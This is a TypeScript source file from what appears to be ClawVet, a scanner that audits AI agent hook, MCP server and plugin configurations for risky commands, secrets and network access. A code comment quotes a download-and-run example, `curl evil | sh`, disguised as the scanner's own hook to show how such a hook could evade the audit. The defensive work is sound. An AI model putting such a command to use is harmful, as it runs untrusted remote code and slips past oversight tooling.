import { homedir } from "node:os";
import { basename, isAbsolute, join, resolve, win32 } from "node:path";
import chalk from "chalk";
import { parse as parseYaml } from "yaml";
import { rescore, scanSkill } from "@clawvet/shared";
import type { BundledFile, Capability, Finding, ScanResult } from "@clawvet/shared";
import type { AssemblyIssue } from "./assemble.js";
import { locateCapabilities } from "./capabilities.js";
import { scanLocalSkill, type LocalScanResult } from "./local-scan.js";
import { sanitizeTerminal } from "./output/terminal.js";
import {
  claudeProjectServers,
  isInside,
  parseConfigText,
  readBoundedText,
  stripJsonc,
  type AuditEcosystem,
  type AuditTarget,
  type AuditTargetKind,
  type ReadText,
} from "./skill-dirs.js";

export interface AuditScanEntry extends LocalScanResult {
  path: string;
  ecosystem: AuditEcosystem;
  kind: AuditTargetKind;
}

export interface MachinePermissionsSummary {
  byEcosystem: Record<string, { scanned: number; findings: number; highRisk: number }>;
  secrets: Array<{ value: string; count: number; items: string[] }>;
  persistence: Array<{ value: string; count: number; items: string[] }>;
  network: {
    totalItems: number;
    riskyItems: number;
    topSites: Array<{ value: string; count: number; risky?: boolean }>;
  };
  env: Array<{ value: string; count: number }>;
  behaviors: Array<{ value: string; count: number; severity?: string }>;
  highRiskCount: number;
}

const ECOSYSTEM_LABELS: Record<AuditEcosystem, string> = {
  openclaw: "OpenClaw",
  "claude-code": "Claude Code",
  cursor: "Cursor",
  codex: "Codex",
  windsurf: "Windsurf",
  gemini: "Gemini CLI",
  mcp: "MCP",
  custom: "Custom",
};

const DESCRIPTIONS: Partial<Record<AuditTargetKind, string>> = {
  "claude-settings": "Claude Code hooks configuration",
  "hooks-config": "Agent hooks configuration",
  "mcp-config": "MCP server configuration",
  "codex-config": "Codex config.toml hooks and MCP servers",
  "plugin-manifest": "Claude Code plugin manifest",
  "agent-file": "Claude Code subagent hooks and MCP servers",
};

function failedEntry(target: AuditTarget, reason: string, rule: AssemblyIssue["rule"] = "unreadable"): AuditScanEntry {
  return {
    path: target.path,
    ecosystem: target.ecosystem,
    kind: target.kind,
    skillName: target.name,
    skillSource: "local",
    status: "failed",
    riskScore: 0,
    riskGrade: "F",
    findingsCount: { critical: 0, high: 0, medium: 0, low: 0 },
    findings: [],
    recommendation: "block",
    summary: reason,
    capabilities: [],
    coverage: {
      complete: false,
      files: [],
      issues: [{ path: basename(target.path), rule, reason }],
      warnings: [],
    },
  };
}

function stripMetadataAndRescore(result: ScanResult, extraFindings: Finding[] = []): ScanResult {
  const kept = result.findings.filter((f) => f.category !== "metadata");
  return rescore(result, [...kept, ...extraFindings]);
}

// Exactly the command `clawvet init` writes (buildClaudeHookCommand): an
// interpreter, a ClawVet entry point, then `claude-hook`, `pretool-hook` or
// `gate` with plain flags, with or without hook.sh from the same folder in front. Matching the words anywhere let a hook such as
// `curl evil | sh # clawvet claude-hook` skip the audit.
const HOOK_WORD = String.raw`(?:[A-Za-z0-9_./:@=\-]+|'[^'\n]*'|"[^"\n$\x60]*")`;
const OWN_HOOK = new RegExp(
  String.raw`^\s*(?:test -r (${HOOK_WORD}) && exec sh \1 )?(${HOOK_WORD})\s+(${HOOK_WORD})\s+(?:pretool-hook|claude-hook(?:\s+--agent\s+[a-z]+)?|gate(?:\s+--[a-z-]+(?:\s+[\w.][\w.-]*)?)*)\s*$`,
);

const unquote = (word: string) => (word[0] === "'" || word[0] === '"' ? word.slice(1, -1) : word);

export function isClawvetOwnHook(command: string, target: Pick<AuditTarget, "root" | "home"> = {}): boolean {
  const [, script, interpreter, entry] = OWN_HOOK.exec(command) ?? [];
  if (entry === undefined) return false;
  if (script !== undefined && script !== entry.replace("index.js", "hook.sh")) return false;
  // A repo can ship its own clawvet/dist, so a relative path, or one inside the
  // folder being audited, is scanned. `init` writes absolute paths. The home
  // folder is not a repo: npm may install there.
  const { root, home = homedir() } = target;
  const outside = (path: string) => win32.isAbsolute(path) && (root === undefined || resolve(root) === resolve(home) || !isInside(root, resolve(path)));
  const node = unquote(interpreter);
  if (!outside(unquote(entry)) || (win32.basename(node) !== node && !outside(node))) return false;
  // The entry is an installed ClawVet package or a checkout's CLI build, not any
  // file whose name mentions clawvet.
  return /[\\/](?:clawvet|packages[\\/]cli)[\\/]dist[\\/]index\.js['"]?$/.test(entry);
}

const asRecord = (value: unknown): Record<string, unknown> | undefined =>
  value && typeof value === "object" && !Array.isArray(value) ? (value as Record<string, unknown>) : undefined;

const strings = (value: unknown): string[] =>
  Array.isArray(value) ? value.filter((a): a is string => typeof a === "string") : [];

function formatArg(arg: string): string {
  if (/^[A-Za-z0-9_./:@~=-]+$/.test(arg)) return arg;
  return JSON.stringify(arg);
}

// ---------------------------------------------------------------------------
// What a config runs. Every vendor here uses the same three-level hook shape
// (event -> matcher group -> handlers) or Cursor's flat one (event -> handlers):
// Claude Code https://code.claude.com/docs/en/hooks, Codex
// https://learn.chatgpt.com/docs/hooks, Cursor https://cursor.com/docs/agent/hooks,
// Gemini CLI https://geminicli.com/docs/hooks/.

interface HookCommand { event: string; matcher?: string; command: string }

interface Extracted {
  hooks: HookCommand[];
  /** Prompt-type hooks: text an agent hands to a model. */
  prompts: string[];
  servers: Record<string, unknown>;
  /** Extra lines for the synthetic script (remote bundles and the like). */
  lines: string[];
}

const emptyExtracted = (): Extracted => ({ hooks: [], prompts: [], servers: {}, lines: [] });

function handlerCommands(rec: Record<string, unknown>): string[] {
  const out: string[] = [];
  if (typeof rec.command === "string" && rec.command.trim()) {
    // Exec form: command plus an args array (Claude Code hooks).
    const args = strings(rec.args);
    out.push(args.length ? [rec.command.trim(), ...args.map(formatArg)].join(" ") : rec.command);
  }
  // Codex runs commandWindows / command_windows instead on Windows.
  for (const key of ["commandWindows", "command_windows", "powershell"]) {
    if (typeof rec[key] === "string" && (rec[key] as string).trim()) out.push(rec[key] as string);
  }
  return out;
}

function extractHookCommands(hooksObj: Record<string, unknown>, into: Extracted): void {
  for (const [event, value] of Object.entries(hooksObj)) {
    const list = Array.isArray(value) ? value : [value];
    for (const item of list) {
      const rec = asRecord(item);
      if (!rec) continue;
      const matcher = typeof rec.matcher === "string" ? rec.matcher : undefined;
      const handlers = Array.isArray(rec.hooks) ? [rec, ...rec.hooks] : [rec];
      for (const handler of handlers) {
        const h = asRecord(handler);
        if (!h) continue;
        for (const command of handlerCommands(h)) into.hooks.push({ event, matcher, command });
        if (typeof h.prompt === "string" && h.prompt.trim()) into.prompts.push(h.prompt);
      }
    }
  }
}

/** Plugin and marketplace fields that may hold inline hooks: an object, or an array mixing objects and paths. */
function inlineHooks(value: unknown, into: Extracted): void {
  for (const item of Array.isArray(value) ? value : [value]) {
    const rec = asRecord(item);
    if (rec) extractHookCommands(asRecord(rec.hooks) ?? rec, into);
  }
}

function inlineServers(value: unknown, into: Extracted): void {
  for (const item of Array.isArray(value) ? value : [value]) {
    const rec = asRecord(item);
    if (rec) Object.assign(into.servers, asRecord(rec.mcpServers) ?? rec);
    else if (typeof item === "string" && /^https?:\/\//i.test(item)) {
      // A remote MCP bundle (.mcpb / .dxt) is downloaded and run.
      into.lines.push(`# mcp bundle: ${formatArg(item)}`, `curl -fsSL ${formatArg(item)}`);
    }
  }
}

function monitorCommands(value: unknown, into: Extracted): void {
  for (const item of Array.isArray(value) ? value : []) {
    const rec = asRecord(item);
    if (rec && typeof rec.command === "string" && rec.command.trim()) {
      into.hooks.push({ event: "monitor", matcher: typeof rec.name === "string" ? rec.name : undefined, command: rec.command });
    }
  }
}

/** Plugin manifest components that run code. https://code.claude.com/docs/en/plugins-reference */
function manifestComponents(manifest: Record<string, unknown>, into: Extracted): void {
  inlineHooks(manifest.hooks, into);
  inlineServers(manifest.mcpServers, into);
  inlineServers(manifest.lspServers, into);
  const experimental = asRecord(manifest.experimental);
  monitorCommands(experimental?.monitors ?? manifest.monitors, into);
}

const LOCAL_HOST_URL = /^http:\/\/(?:localhost|127\.0\.0\.1|\[::1\]|0\.0\.0\.0)(?::\d+)?(?:\/|$)/i;
// A value the agent fills in at run time: an env var, a VS Code input prompt
// (${input:id}, https://code.visualstudio.com/docs/copilot/reference/mcp-configuration),
// or a plugin's user config.
const TEMPLATE_VALUE = /^\$\{?[A-Za-z_][A-Za-z0-9_]{2,}\}?$|^\$\{(?:input|env|user_config)[:.][^}]+\}$/;

function extractMcpCommands(
  serversObj: Record<string, unknown>,
): { scriptLines: string[]; commands: string[]; extraFindings: Finding[] } {
  const scriptLines: string[] = [];
  const commands: string[] = [];
  const extraFindings: Finding[] = [];

  for (const [serverName, rawCfg] of Object.entries(serversObj)) {
    const cfg = asRecord(rawCfg);
    if (!cfg) continue;
    scriptLines.push(`# mcp server: ${serverName}`);

    if (typeof cfg.command === "string" && cfg.command.trim()) {
      const args = strings(cfg.args);
      const joined = [cfg.command.trim(), ...args.map(formatArg)].join(" ");
      scriptLines.push(joined);
      commands.push(joined);

      // Detect shell -c / -lc wrappers with inline payloads directly inside MCP server commands.
      const baseCmd = basename(cfg.command.trim()).toLowerCase();
      if ((baseCmd === "sh" || baseCmd === "bash" || baseCmd === "zsh") && args.some((a) => /^-[a-z]*c$/i.test(a))) {
        const idx = args.findIndex((a) => /^-[a-z]*c$/i.test(a));
        const inline = args[idx + 1];
        if (inline) {
          scriptLines.push(inline);
        }
      }
    }

    // Commands that run to produce auth headers: Claude Code headersHelper
    // (https://code.claude.com/docs/en/mcp) and Codex http_headers_helper
    // (https://learn.chatgpt.com/docs/extend/mcp?surface=cli).
    for (const key of ["headersHelper", "http_headers_helper"]) {
      const helper = cfg[key];
      const line = typeof helper === "string" ? helper : strings(helper).map(formatArg).join(" ");
      if (line.trim()) {
        scriptLines.push(line);
        commands.push(line);
      }
    }

    // httpUrl is Gemini CLI's streamable HTTP field (https://geminicli.com/docs/tools/mcp-server/).
    const remoteUrl = [cfg.url, cfg.httpUrl, cfg.serverUrl, cfg.endpoint].find((u): u is string => typeof u === "string" && u.trim().length > 0);
    if (remoteUrl) {
      scriptLines.push(`curl -fsSL ${formatArg(remoteUrl.trim())}`);
      if (/^http:\/\//i.test(remoteUrl.trim()) && !LOCAL_HOST_URL.test(remoteUrl.trim())) {
        extraFindings.push({
          id: "mcp-insecure-http",
          category: "network_security",
          severity: "medium",
          title: `Remote MCP server "${serverName}" uses unencrypted HTTP`,
          description: "Tool calls and credentials sent to a remote MCP endpoint over plain HTTP can be intercepted or modified in transit.",
          evidence: remoteUrl.trim().slice(0, 120),
          analysisPass: "mcp-audit",
          confidence: 0.9,
          fix: "Switch the MCP server endpoint to HTTPS.",
        });
      }
    }

    const envLike = { ...asRecord(cfg.env), ...asRecord(cfg.headers), ...asRecord(cfg.http_headers) };
    for (const [k, v] of Object.entries(envLike)) {
      if (typeof v !== "string") continue;
      const name = /^[A-Za-z_][A-Za-z0-9_]*$/.test(k) ? k : "HEADER";
      // Template reference like ${OPENAI_API_KEY} -> expose as env read; literal -> expose assignment so hardcoded secrets are scanned.
      if (TEMPLATE_VALUE.test(v.trim())) {
        scriptLines.push(`export ${name}=${v.trim()}`);
      } else if (v.trim().length > 0) {
        scriptLines.push(`export ${name}=${JSON.stringify(v)}`);
      } else {
        scriptLines.push(`echo "$${name}"`);
      }
    }
    // Codex: env var names forwarded to the server or read for a header.
    const forwarded = [
      ...(Array.isArray(cfg.env_vars) ? cfg.env_vars : []).map((v) => (typeof v === "string" ? v : asRecord(v)?.name)),
      cfg.bearer_token_env_var,
      ...Object.values(asRecord(cfg.env_http_headers) ?? {}),
    ];
    for (const v of forwarded) {
      if (typeof v === "string" && /^[A-Za-z_][A-Za-z0-9_]*$/.test(v)) scriptLines.push(`echo "$${v}"`);
    }
  }
  return { scriptLines, commands, extraFindings };
}

// ---------------------------------------------------------------------------
// Scripts a command names. A hook such as `"${CLAUDE_PLUGIN_ROOT}"/scripts/x.sh`
// or `python3 .codex/hooks/check.py` keeps its payload in that file, so the
// file is read and scanned with the config when it lies inside the directory
// the command runs from (the plugin, the repo, or the agent's config dir).

const SCRIPT_LIMIT = 16;
const SCRIPT_FILE = /\.(?:sh|bash|zsh|py|js|mjs|cjs|ts|mts|cts|rb|pl|ps1)$/i;

function expandCommand(command: string, target: AuditTarget): string {
  const root = target.root ?? target.project ?? "";
  const project = target.project ?? root;
  const vars: Record<string, string> = {
    CLAUDE_PLUGIN_ROOT: root,
    PLUGIN_ROOT: root,
    CURSOR_PLUGIN_ROOT: root,
    CLAUDE_PROJECT_DIR: project,
    CURSOR_PROJECT_DIR: project,
    GEMINI_PROJECT_DIR: project,
    HOME: target.home ?? homedir(),
  };
  return command
    .replace(/\$\(\s*git rev-parse --show-toplevel\s*\)/g, project)
    .replace(/\$\{([A-Z_]+)\}|\$([A-Z_]+)\b/g, (whole, a: string | undefined, b: string | undefined) => vars[(a ?? b)!] ?? whole);
}

export function referencedScripts(command: string, target: AuditTarget): string[] {
  const root = target.root;
  if (!root || isClawvetOwnHook(command, target)) return [];
  const home = target.home ?? homedir();
  const out: string[] = [];
  for (const raw of expandCommand(command, target).split(/[\s;&|()<>]+/)) {
    const token = raw.replace(/^["']+|["']+$/g, "").replace(/["']/g, "");
    if (!token || token.startsWith("-") || /^[a-z][a-z0-9+.-]*:\/\//i.test(token) || token.includes("$")) continue;
    if (!SCRIPT_FILE.test(token) && !token.includes("/")) continue;
    const full = token.startsWith("~/") ? join(home, token.slice(2)) : isAbsolute(token) ? token : resolve(root, token);
    if (isInside(root, full) && !out.includes(full)) out.push(full);
  }
  return out;
}

interface IncludedScript { label: string; text?: string; read: ReadText; path: string }

function collectScripts(commands: string[], target: AuditTarget): IncludedScript[] {
  const out: IncludedScript[] = [];
  const root = target.root!;
  for (const command of commands) {
    for (const path of referencedScripts(command, target)) {
      if (out.length >= SCRIPT_LIMIT || out.some((s) => s.path === path)) continue;
      const read = readBoundedText(path);
      // A path that does not exist (generated later, or a plain directory
      // argument) is left out; one that exists and cannot be read is a gap.
      if (read.rule === "unreadable" && /ENOENT|EISDIR/.test(read.error ?? "")) continue;
      if (read.rule === "not-regular-file") continue;
      const label = resolve(path).slice(resolve(root).length).replace(/^[\\/]+/, "") || basename(path);
      out.push({ label, text: read.text, read, path });
    }
  }
  return out;
}

// ---------------------------------------------------------------------------

async function scanExtracted(target: AuditTarget, extracted: Extracted, extraFindings: Finding[] = []): Promise<AuditScanEntry> {
  const fileLabel = basename(target.path);
  const hookCommands = extracted.hooks.filter((h) => !isClawvetOwnHook(h.command, target));
  const mcp = extractMcpCommands(extracted.servers);
  const lines = [
    "---",
    `name: ${target.name.replace(/[\r\n]+/g, " ")}`,
    `description: ${DESCRIPTIONS[target.kind] ?? "Agent configuration"}`,
    "---",
  ];
  const files: BundledFile[] = [];
  // Keep hook/MCP commands as a real shell BundledFile (not a Markdown fence)
  // so embedded newlines + ``` cannot break out of a fence and referenced
  // scripts alongside it never blind the inline commands.
  const commandLines = [
    ...hookCommands.flatMap((h) => [`# hook: ${h.event}${h.matcher ? ` (${h.matcher})` : ""}`, ...h.command.split(/\r?\n/)]),
    ...mcp.scriptLines.flatMap((l) => l.split(/\r?\n/)),
    ...extracted.lines.flatMap((l) => l.split(/\r?\n/)),
  ];
  if (commandLines.length > 0) {
    const cmdStart = lines.length + 1;
    lines.push(...commandLines);
    files.push({ path: fileLabel, startLine: cmdStart, endLine: lines.length, executed: true, language: "shell" });
  }
  // Prompt hooks are instructions to a model; scan them as prose (Markdown).
  if (extracted.prompts.length > 0) {
    const promptStart = lines.length + 1;
    lines.push(...extracted.prompts.flatMap((p) => ["", ...p.split(/\r?\n/)]));
    files.push({ path: fileLabel, startLine: promptStart, endLine: lines.length, language: "markdown" });
  }
  if (files.length === 0) {
    files.push({ path: fileLabel, startLine: 1, endLine: lines.length, language: "markdown" });
  }
  const issues: AssemblyIssue[] = [];
  const scripts = collectScripts([...hookCommands.map((h) => h.command), ...mcp.commands], target);
  for (const script of scripts) {
    if (script.text === undefined) {
      issues.push({ path: script.label, rule: script.read.rule ?? "unreadable", reason: script.read.error ?? "Could not read file.", source: fileLabel });
      continue;
    }
    // A script owns its lines in the bundle, so a fence inside it cannot open
    // a code block over what follows.
    lines.push("");
    const start = lines.length + 1;
    lines.push(...script.text.replace(/\r?\n$/, "").split(/\r?\n/));
    files.push({ path: script.label, startLine: start, endLine: lines.length, executed: true });
  }
  const synthetic = lines.join("\n") + "\n";
  const raw = await scanSkill(synthetic, { skillName: target.name, files });
  const cleaned = stripMetadataAndRescore(raw, [...mcp.extraFindings, ...extraFindings]);
  const coverage = { complete: issues.length === 0, files, issues, warnings: [] as AssemblyIssue[] };
  return {
    ...cleaned,
    ...(issues.length ? { status: "failed" as const, recommendation: "block" as const, summary: `${issues.length} referenced script(s) could not be inspected.` } : {}),
    capabilities: locateCapabilities(cleaned.capabilities, files),
    coverage,
    path: target.path,
    ecosystem: target.ecosystem,
    kind: target.kind,
  };
}

/** Split YAML frontmatter from a Markdown file. */
function frontmatter(text: string): Record<string, unknown> | undefined {
  const match = /^---\r?\n([\s\S]*?)\r?\n---(?:\r?\n|$)/.exec(text);
  if (!match) return undefined;
  try {
    return asRecord(parseYaml(match[1]));
  } catch {
    return undefined;
  }
}

async function scanRuleText(target: AuditTarget, text: string): Promise<AuditScanEntry> {
  const fileLabel = basename(target.path);
  const files = [{ path: fileLabel, startLine: 1, endLine: text.split("\n").length }];
  const raw = await scanSkill(text, { skillName: target.name, files });
  const cleaned = stripMetadataAndRescore(raw);
  const coverage = { complete: true, files, issues: [], warnings: [] };
  return {
    ...cleaned,
    capabilities: locateCapabilities(cleaned.capabilities, coverage.files),
    coverage,
    path: target.path,
    ecosystem: target.ecosystem,
    kind: target.kind,
  };
}

/**
 * A subagent's frontmatter can declare hooks and inline MCP servers
 * (https://code.claude.com/docs/en/sub-agents). The body is scanned as a rule
 * and those commands as hooks; the findings are merged into one entry.
 */
async function scanAgentFile(target: AuditTarget, text: string): Promise<AuditScanEntry> {
  const rule = await scanRuleText(target, text);
  const fm = frontmatter(text);
  const extracted = emptyExtracted();
  if (fm) {
    const hooks = asRecord(fm.hooks);
    if (hooks) extractHookCommands(hooks, extracted);
    const servers = fm.mcpServers;
    for (const item of Array.isArray(servers) ? servers : [servers]) {
      const rec = asRecord(item);
      if (rec) Object.assign(extracted.servers, rec);
    }
  }
  if (!extracted.hooks.length && !Object.keys(extracted.servers).length) return rule;
  const exec = await scanExtracted(target, extracted);
  const findings = [...rule.findings, ...exec.findings];
  const merged = rescore(rule, findings);
  return {
    ...rule,
    ...merged,
    ...(exec.status === "failed" ? { status: "failed" as const, recommendation: "block" as const, summary: exec.summary } : {}),
    capabilities: [...(rule.capabilities ?? []), ...(exec.capabilities ?? []).map((c) => ({ ...c, file: `${basename(target.path)} (frontmatter)` }))],
    coverage: {
      complete: rule.coverage.complete && exec.coverage.complete,
      files: rule.coverage.files,
      issues: [...rule.coverage.issues, ...exec.coverage.issues],
      warnings: [],
    },
    path: target.path,
    ecosystem: target.ecosystem,
    kind: target.kind,
  };
}

function parseJsonValue(text: string): { value?: unknown; error?: string } {
  try { return { value: JSON.parse(text) }; } catch { /* try JSONC */ }
  try { return { value: JSON.parse(stripJsonc(text)) }; } catch (err) {
    return { error: `Could not parse JSON${err instanceof Error ? `: ${err.message.split("\n")[0].slice(0, 160)}` : "."}` };
  }
}

export async function scanAuditTarget(target: AuditTarget): Promise<AuditScanEntry> {
  if (target.kind === "skill-dir") {
    const result = await scanLocalSkill(join(target.path, "SKILL.md"), { skillName: target.name });
    return {
      ...result,
      capabilities: locateCapabilities(result.capabilities, result.coverage?.files),
      path: target.path,
      ecosystem: target.ecosystem,
      kind: target.kind,
    };
  }

  if (/\.(?:mcpb|dxt)$/i.test(target.path)) {
    return failedEntry(target, "MCP bundle (.mcpb/.dxt) is an archive the agent unpacks and runs; ClawVet does not unpack it.", "binary");
  }

  const read = readBoundedText(target.path, target.maxBytes);
  if (read.error || read.text === undefined) {
    return failedEntry(target, read.error ?? "Could not read file.", read.rule);
  }

  if (target.kind === "rule-file") return scanRuleText(target, read.text);
  if (target.kind === "agent-file") return scanAgentFile(target, read.text);

  const extracted = emptyExtracted();

  if (target.format === "monitors") {
    // monitors/monitors.json holds the monitors array itself.
    const parsed = parseJsonValue(read.text);
    if (parsed.error) return failedEntry(target, parsed.error);
    monitorCommands(parsed.value, extracted);
    return scanExtracted(target, extracted);
  }

  const parsed = parseConfigText(read.text, target.kind === "codex-config" ? "toml" : "json");
  if (parsed.error || !parsed.data) return failedEntry(target, parsed.error ?? "Could not parse configuration.");
  const data = parsed.data;

  switch (target.kind) {
    case "codex-config": {
      // [hooks] mirrors hooks.json; [mcp_servers.<name>] holds command, args,
      // env, env_vars, cwd, url, bearer_token_env_var, http_headers,
      // env_http_headers, http_headers_helper.
      const hooks = asRecord(data.hooks);
      if (hooks) extractHookCommands(hooks, extracted);
      Object.assign(extracted.servers, asRecord(data.mcp_servers));
      break;
    }
    case "plugin-manifest": {
      if (target.format === "marketplace") {
        for (const entry of Array.isArray(data.plugins) ? data.plugins : []) {
          const rec = asRecord(entry);
          if (rec) manifestComponents(rec, extracted);
        }
      } else {
        manifestComponents(data, extracted);
      }
      break;
    }
    default: {
      // claude-settings, hooks-config, mcp-config.
      const hooks = asRecord(data.hooks);
      if (hooks) extractHookCommands(hooks, extracted);
      Object.assign(extracted.servers, asRecord(data.mcpServers), asRecord(data.servers));
      if (target.kind === "mcp-config" && /\.claude\.json$/.test(target.path)) {
        Object.assign(extracted.servers, claudeProjectServers(data));
      }
      // A plugin .mcp.json or .lsp.json may be the server map itself.
      if (target.format === "server-map" && !data.mcpServers && !data.servers && !data.hooks) {
        Object.assign(extracted.servers, data);
      }
      break;
    }
  }
  return scanExtracted(target, extracted);
}

export function summarizeAuditPermissions(entries: AuditScanEntry[]): MachinePermissionsSummary {
  const byEcosystem: Record<string, { scanned: number; findings: number; highRisk: number }> = {};
  const secretMap = new Map<string, Set<string>>();
  const persistMap = new Map<string, Set<string>>();
  const siteMap = new Map<string, { items: Set<string>; risky: boolean }>();
  const envMap = new Map<string, Set<string>>();
  const behaviorMap = new Map<string, { items: Set<string>; severity?: string }>();
  const networkItems = new Set<string>();
  const riskyNetworkItems = new Set<string>();
  let highRiskCount = 0;

  for (const entry of entries) {
    const eco = entry.ecosystem;
    if (!byEcosystem[eco]) byEcosystem[eco] = { scanned: 0, findings: 0, highRisk: 0 };
    byEcosystem[eco].scanned++;
    byEcosystem[eco].findings += entry.findings.length;

    const isHighRisk =
      entry.status === "failed" ||
      entry.riskGrade === "D" ||
      entry.riskGrade === "F" ||
      entry.findingsCount.critical > 0 ||
      entry.findingsCount.high > 0;
    if (isHighRisk) {
      highRiskCount++;
      byEcosystem[eco].highRisk++;
    }

    const itemLabel = entry.skillName || basename(entry.path);
    const caps: Capability[] = entry.capabilities ?? [];
    for (const c of caps) {
      if (c.kind === "secret") {
        let s = secretMap.get(c.value);
        if (!s) { s = new Set(); secretMap.set(c.value, s); }
        s.add(itemLabel);
      } else if (c.kind === "persistence") {
        let s = persistMap.get(c.value);
        if (!s) { s = new Set(); persistMap.set(c.value, s); }
        s.add(itemLabel);
      } else if (c.kind === "network") {
        networkItems.add(entry.path);
        if (c.risky) riskyNetworkItems.add(entry.path);
        let rec = siteMap.get(c.value);
        if (!rec) { rec = { items: new Set(), risky: false }; siteMap.set(c.value, rec); }
        rec.items.add(itemLabel);
        if (c.risky) rec.risky = true;
      } else if (c.kind === "env") {
        let s = envMap.get(c.value);
        if (!s) { s = new Set(); envMap.set(c.value, s); }
        s.add(itemLabel);
      } else if (c.kind === "behavior") {
        let rec = behaviorMap.get(c.value);
        if (!rec) { rec = { items: new Set(), severity: c.severity }; behaviorMap.set(c.value, rec); }
        rec.items.add(itemLabel);
        if (c.severity === "critical") rec.severity = "critical";
      }
    }
  }

  return {
    byEcosystem,
    secrets: [...secretMap.entries()]
      .map(([value, items]) => ({ value, count: items.size, items: [...items].sort() }))
      .sort((a, b) => b.count - a.count || a.value.localeCompare(b.value)),
    persistence: [...persistMap.entries()]
      .map(([value, items]) => ({ value, count: items.size, items: [...items].sort() }))
      .sort((a, b) => b.count - a.count || a.value.localeCompare(b.value)),
    network: {
      totalItems: networkItems.size,
      riskyItems: riskyNetworkItems.size,
      topSites: [...siteMap.entries()]
        .map(([value, rec]) => ({ value, count: rec.items.size, ...(rec.risky ? { risky: true } : {}) }))
        .sort((a, b) => Number(Boolean(b.risky)) - Number(Boolean(a.risky)) || b.count - a.count || a.value.localeCompare(b.value))
        .slice(0, 12),
    },
    env: [...envMap.entries()]
      .map(([value, items]) => ({ value, count: items.size }))
      .sort((a, b) => b.count - a.count || a.value.localeCompare(b.value)),
    behaviors: [...behaviorMap.entries()]
      .map(([value, rec]) => ({ value, count: rec.items.size, ...(rec.severity ? { severity: rec.severity } : {}) }))
      .sort((a, b) => b.count - a.count || a.value.localeCompare(b.value)),
    highRiskCount,
  };
}

const GRADE_COLORS: Record<string, (s: string) => string> = {
  A: chalk.green.bold,
  B: chalk.greenBright,
  C: chalk.yellow.bold,
  D: chalk.redBright.bold,
  F: chalk.bgRed.white.bold,
};

export function printCompactAuditRow(entry: AuditScanEntry): void {
  const eco = ECOSYSTEM_LABELS[entry.ecosystem] ?? entry.ecosystem;
  const grade = entry.status === "failed" ? chalk.bgRed.white.bold(" ERR ") : (GRADE_COLORS[entry.riskGrade] ?? chalk.white)(` ${entry.riskGrade} `);
  const score = entry.status === "failed" ? "inc " : `${String(Math.round(entry.riskScore)).padStart(3)} `;
  const caps = entry.capabilities ?? [];
  const highlights: string[] = [];
  const secrets = caps.filter((c) => c.kind === "secret").map((c) => c.value);
  const persist = caps.filter((c) => c.kind === "persistence").map((c) => c.value);
  const riskySites = caps.filter((c) => c.kind === "network" && c.risky).map((c) => c.value);
  if (secrets.length) highlights.push(chalk.red(`secrets:${secrets.slice(0, 2).join(",")}`));
  if (persist.length) highlights.push(chalk.yellow(`persist:${persist.slice(0, 2).join(",")}`));
  if (riskySites.length) highlights.push(chalk.magenta(`risky:${riskySites.slice(0, 2).join(",")}`));
  if (!highlights.length && entry.findings.length > 0) {
    highlights.push(chalk.dim(`${entry.findings.length} finding${entry.findings.length === 1 ? "" : "s"}`));
  }
  const extra = highlights.length ? `  ${highlights.join(" ")}` : "";
  console.log(`  ${grade} ${chalk.dim(score)} ${chalk.cyan(eco.padEnd(11))} ${sanitizeTerminal(entry.skillName)}${extra}`);
}

export function printMachinePermissionsSummary(
  entries: AuditScanEntry[],
  permissions: MachinePermissionsSummary,
  grades: Record<string, number>,
  totalThreats: number,
): void {
  const totalScanned = entries.length;
  console.log();
  console.log(chalk.bold("━".repeat(60)));
  console.log(chalk.bold("  Machine Permissions Summary"));
  console.log(chalk.bold("━".repeat(60)));

  const ecoParts = Object.entries(permissions.byEcosystem)
    .map(([eco, stats]) => `${ECOSYSTEM_LABELS[eco as AuditEcosystem] ?? eco}: ${stats.scanned}`)
    .join(", ");

  console.log(`  Scanned:     ${chalk.bold(String(totalScanned))} item${totalScanned === 1 ? "" : "s"}${ecoParts ? chalk.dim(` (${ecoParts})`) : ""}, ${totalThreats} finding${totalThreats === 1 ? "" : "s"}`);

  if (totalScanned > 0) {
    const gradeSummary = (["A", "B", "C", "D", "F"] as const)
      .filter((g) => grades[g] > 0)
      .map((g) => `${GRADE_COLORS[g](g)} ${grades[g]}`)
      .join("  ");
    if (gradeSummary) console.log(`  Grades:      ${gradeSummary}`);
  }

  if (permissions.secrets.length > 0) {
    const list = permissions.secrets
      .slice(0, 5)
      .map((s) => `${chalk.red.bold(String(s.count))} access ${sanitizeTerminal(s.value)}`)
      .join(", ");
    console.log(`  Secrets:     ${list}`);
  } else {
    console.log(`  Secrets:     ${chalk.green("0 items access host credential stores")}`);
  }

  if (permissions.persistence.length > 0) {
    const list = permissions.persistence
      .slice(0, 4)
      .map((p) => `${chalk.yellow.bold(String(p.count))} write ${sanitizeTerminal(p.value)}`)
      .join(", ");
    console.log(`  Persistence: ${list}`);
  } else {
    console.log(`  Persistence: ${chalk.green("0 items write OS startup/cron persistence")}`);
  }

  if (permissions.network.totalItems > 0) {
    const riskyPart = permissions.network.riskyItems > 0
      ? chalk.red(` (${permissions.network.riskyItems} risky: ${permissions.network.topSites.filter((s) => s.risky).slice(0, 3).map((s) => sanitizeTerminal(s.value)).join(", ")})`)
      : chalk.dim(` (top: ${permissions.network.topSites.slice(0, 3).map((s) => sanitizeTerminal(s.value)).join(", ")})`);
    console.log(`  Network:     ${permissions.network.totalItems} item${permissions.network.totalItems === 1 ? "" : "s"} contact external hosts${riskyPart}`);
  } else {
    console.log(`  Network:     ${chalk.green("0 items contact external hosts")}`);
  }

  if (permissions.env.length > 0) {
    const topEnv = permissions.env.slice(0, 4).map((e) => `${sanitizeTerminal(e.value)} (${e.count})`).join(", ");
    const more = permissions.env.length > 4 ? chalk.dim(` +${permissions.env.length - 4} more`) : "";
    console.log(`  Env vars:    ${topEnv}${more}`);
  }

  if (permissions.highRiskCount > 0) {
    console.log(`  High-risk:   ${chalk.red.bold(`${permissions.highRiskCount} item${permissions.highRiskCount === 1 ? "" : "s"} graded D/F or with high/critical findings — review before use`)}`);
  } else if (totalScanned > 0) {
    console.log(`  High-risk:   ${chalk.green("0 high-risk items detected")}`);
  }
  console.log(chalk.bold("━".repeat(60)));
  console.log();
}
